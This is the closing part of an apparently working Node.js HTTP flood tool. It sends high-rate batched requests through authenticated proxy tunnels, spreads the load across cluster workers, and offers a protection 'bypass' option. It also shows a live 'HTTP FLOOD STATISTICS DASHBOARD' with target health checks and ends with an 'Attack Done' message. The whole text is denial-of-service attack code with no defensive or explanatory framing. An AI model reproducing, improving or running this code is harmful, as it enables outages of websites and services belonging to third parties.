                        if (!err) {
                            stats.requests += BATCH_SIZE;
                            stats.success += BATCH_SIZE;
                            if (!isFull) {
                                setImmediate(doBatchWrite);
                            } else {
                                setTimeout(doBatchWrite, 1000 / rate);
                            }
                        } else {
                            stats.errors++;
                        }
                    });
                }

                doBatchWrite();
            });
        });

        let connectHeaders = `CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nProxy-Connection: Keep-Alive\r\n`;

        if (proxyUser && proxyPass) {
            const basicToken = Buffer.from(`${proxyUser}:${proxyPass}`).toString('base64');
            connectHeaders += `Proxy-Authorization: Basic ${basicToken}\r\n`;
        }

        netSocket.write(connectHeaders + `\r\n`);
    });

    netSocket.on('error', () => {
        stats.errors++;
        netSocket.destroy();
        go();
    });

    netSocket.setTimeout(10000, () => {
        stats.timeouts++;
        netSocket.destroy();
    });
}

if (cluster.isMaster) {
    console.clear();

    // ==== AGGREGATED STATS ====
    let aggStats = {
        connections: 0,
        connected: 0,
        requests: 0,
        success: 0,
        errors: 0,
        goaway: 0,
        rstStream: 0,
        timeouts: 0,
        statusCodes: {}
    };
    let startTime = Date.now();

    // Nhận stats từ workers
    cluster.on('message', (_worker, msg) => {
        if (msg.type === 'stats') {
            const d = msg.data;
            aggStats.connections += d.connections;
            aggStats.connected += d.connected;
            aggStats.requests += d.requests;
            aggStats.success += d.success;
            aggStats.errors += d.errors;
            aggStats.goaway += d.goaway;
            aggStats.rstStream += d.rstStream;
            aggStats.timeouts += d.timeouts;
            for (const [code, count] of Object.entries(d.statusCodes)) {
                aggStats.statusCodes[code] = (aggStats.statusCodes[code] || 0) + count;
            }
        }
    });

    if (options.debug) {
        console.log(`[>] Target: `.yellow + target.cyan);
        console.log(`[>] Time: `.magenta + duration.toString().cyan, 'seconds');
        console.log(`[>] Rate: `.blue + rate.toString().cyan, 'req/s');
        console.log(`[>] Threads: `.red + threads.toString().cyan);
        console.log(`[>] ProxyFile: ${proxyFile.cyan} | Total: ${proxies.length.toString().cyan}`);
        console.log(`[>] Bypass: ${options.bypass ? 'Enabled'.green : 'Disabled'.red}`);
        console.log('');
    }

    function getTitleFromHTML(html) {
        try {
            const match = html.match(/<title>(.*?)<\/title>/i);
            return match ? match[1].trim() : 'Not Found';
        } catch (e) {
            return 'Error';
        }
    }

    function padRight(str, len) {
        return str.length >= len ? str : str + ' '.repeat(len - str.length);
    }

    function padLeft(str, len) {
        return str.length >= len ? str : ' '.repeat(len - str.length) + str;
    }

    function formatNumber(n) {
        return n.toString().replace(/\B(?=(\d{3})+(?!\d))/g, ',');
    }

    function getColorForCode(code) {
        if (code >= 500) return 'red';
        if (code >= 400) return 'yellow';
        if (code >= 300) return 'cyan';
        if (code >= 200) return 'green';
        return 'white';
    }

    function getBar(pct, width = 20) {
        const filled = Math.round(pct / 100 * width);
        return '[' + '█'.repeat(filled) + '░'.repeat(width - filled) + ']';
    }

    function logDashboard() {
        const elapsed = Math.floor((Date.now() - startTime) / 1000);
        const rps = elapsed > 0 ? Math.round(aggStats.requests / elapsed) : 0;
        const successRate = aggStats.requests > 0 ? ((aggStats.success / aggStats.requests) * 100) : 0;
        const errorRate = aggStats.requests > 0 ? ((aggStats.errors / aggStats.requests) * 100) : 0;

        // Status code distribution
        const totalCodes = Object.values(aggStats.statusCodes).reduce((a, b) => a + b, 0);
        const sortedCodes = Object.entries(aggStats.statusCodes)
            .sort((a, b) => b[1] - a[1])
            .slice(0, 8); // Top 8 codes

        let codeLines = '';
        for (const [code, count] of sortedCodes) {
            const pct = totalCodes > 0 ? ((count / totalCodes) * 100) : 0;
            const color = getColorForCode(parseInt(code));
            codeLines += `\n    ${colors[color](padRight(code, 6))} ${padLeft(formatNumber(count), 10)} ${padLeft(pct.toFixed(1) + '%', 7)}  ${getBar(pct, 15)}`;
        }
        if (sortedCodes.length === 0) {
            codeLines = '\n    ' + '  (no responses yet)'.gray;
        }

        console.clear();
        console.log(`
    ${colors.cyan('┌' + '─'.repeat(56) + '┐')}
    ${colors.cyan('│')}  ${colors.white.bold('HTTP FLOOD STATISTICS DASHBOARD')}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('├' + '─'.repeat(56) + '┤')}
    ${colors.cyan('│')}  Target : ${colors.yellow(target.slice(0, 42))}${' '.repeat(Math.max(0, 43 - target.slice(0, 42).length))}${colors.cyan('│')}
    ${colors.cyan('│')}  Mode   : ${colors.white(options.version === '1' ? 'HTTP/1.1' : 'HTTP/2')} | Bypass: ${options.bypass ? 'ON'.green : 'OFF'.red}${' '.repeat(options.bypass ? 30 : 29)}${colors.cyan('│')}
    ${colors.cyan('│')}  Time   : ${colors.magenta(formatNumber(elapsed) + 's')} / ${duration}s${' '.repeat(Math.max(0, 38 - formatNumber(elapsed).length - duration.toString().length))}${colors.cyan('│')}
    ${colors.cyan('├' + '─'.repeat(56) + '┤')}
    ${colors.cyan('│')}  ${colors.white.bold('CONNECTIONS')}${' '.repeat(44)}${colors.cyan('│')}
    ${colors.cyan('│')}    Total Created  : ${colors.cyan(padLeft(formatNumber(aggStats.connections), 12))}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('│')}    TLS Connected  : ${colors.green(padLeft(formatNumber(aggStats.connected), 12))}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('│')}    Timeouts       : ${colors.yellow(padLeft(formatNumber(aggStats.timeouts), 12))}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('│')}    GOAWAY         : ${colors.red(padLeft(formatNumber(aggStats.goaway), 12))}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('│')}    RST_STREAM     : ${colors.red(padLeft(formatNumber(aggStats.rstStream), 12))}${' '.repeat(22)}${colors.cyan('│')}
    ${colors.cyan('├' + '─'.repeat(56) + '┤')}
    ${colors.cyan('│')}  ${colors.white.bold('REQUESTS')}${' '.repeat(46)}${colors.cyan('│')}
    ${colors.cyan('│')}    Sent           : ${colors.cyan(padLeft(formatNumber(aggStats.requests), 12))}  (${colors.white(formatNumber(rps) + ' req/s')})${' '.repeat(Math.max(0, 13 - formatNumber(rps).length))}${colors.cyan('│')}
    ${colors.cyan('│')}    Success        : ${colors.green(padLeft(formatNumber(aggStats.success), 12))}  ${successRate.toFixed(1)}%${' '.repeat(Math.max(0, 17 - successRate.toFixed(1).length))}${colors.cyan('│')}
    ${colors.cyan('│')}    Errors         : ${colors.red(padLeft(formatNumber(aggStats.errors), 12))}  ${errorRate.toFixed(1)}%${' '.repeat(Math.max(0, 17 - errorRate.toFixed(1).length))}${colors.cyan('│')}
    ${colors.cyan('├' + '─'.repeat(56) + '┤')}
    ${colors.cyan('│')}  ${colors.white.bold('STATUS CODES')}${' '.repeat(43)}${colors.cyan('│')}
    ${colors.cyan('│')}    ${padRight('Code', 6)} ${padLeft('Count', 10)} ${padLeft('Pct', 7)}  ${padRight('Distribution', 15)}${colors.cyan('│')}${codeLines}
    ${colors.cyan('│')}  ${' '.repeat(55)}${colors.cyan('│')}
    ${colors.cyan('│')}  Total Responses: ${colors.white(padLeft(formatNumber(totalCodes), 10))}${' '.repeat(25)}${colors.cyan('│')}
    ${colors.cyan('├' + '─'.repeat(56) + '┤')}
    ${colors.cyan('│')}  ${colors.white.bold('THROUGHPUT')}${' '.repeat(45)}${colors.cyan('│')}
    ${colors.cyan('│')}    ${getBar(Math.min(successRate, 100), 50)}  ${colors.green(successRate.toFixed(1) + '%')}${' '.repeat(Math.max(0, 6 - successRate.toFixed(1).length))}${colors.cyan('│')}
    ${colors.cyan('│')}    Success Rate${' '.repeat(42)}${colors.cyan('│')}
    ${colors.cyan('└' + '─'.repeat(56) + '┘')}
`);
    }

    // Target health check riêng
    function checkTarget() {
        httpx.get(target, { timeout: 5000 })
            .then(res => {
                const title = getTitleFromHTML(res.data);
                let code = res.status;
                const color = getColorForCode(code);
                console.log(`  ${'[HealthCheck]'.cyan} ${title.white} ${colors[color](code)}`);
            })
            .catch(err => {
                if (err.response) {
                    const color = getColorForCode(err.response.status);
                    console.log(`  ${'[HealthCheck]'.cyan} ${colors[color](err.response.status)}`);
                } else {
                    console.log(`  ${'[HealthCheck]'.red} ${err.message}`);
                }
            });
    }

    setInterval(logDashboard, 1000);
    setInterval(checkTarget, 10000);

    for (let i = 0; i < threads; i++) {
        cluster.fork();
    }

    setTimeout(() => {
        logDashboard(); // Final stats
        if (options.debug) console.log(`\n ${'Attack Done'.red.bold} | Total sent: ${formatNumber(aggStats.requests)} requests`);
        process.exit(0);
    }, duration * 1000);

} else {
    initCookies();

    // ==== HIGH PERF: Burst spawn connections ====
    // Spawn initial burst, then maintain with interval
    const CONNS_PER_WORKER = Math.max(1, Math.ceil(rate / Math.max(BATCH_SIZE, 1)));

    // Initial burst - ramp up nhanh
    for (let i = 0; i < CONNS_PER_WORKER; i++) {
        setImmediate(go);
    }

    // Maintain connections - spawn thêm khi cần
    setInterval(() => {
        go();
    }, Math.max(1, 1000 / CONNS_PER_WORKER));
}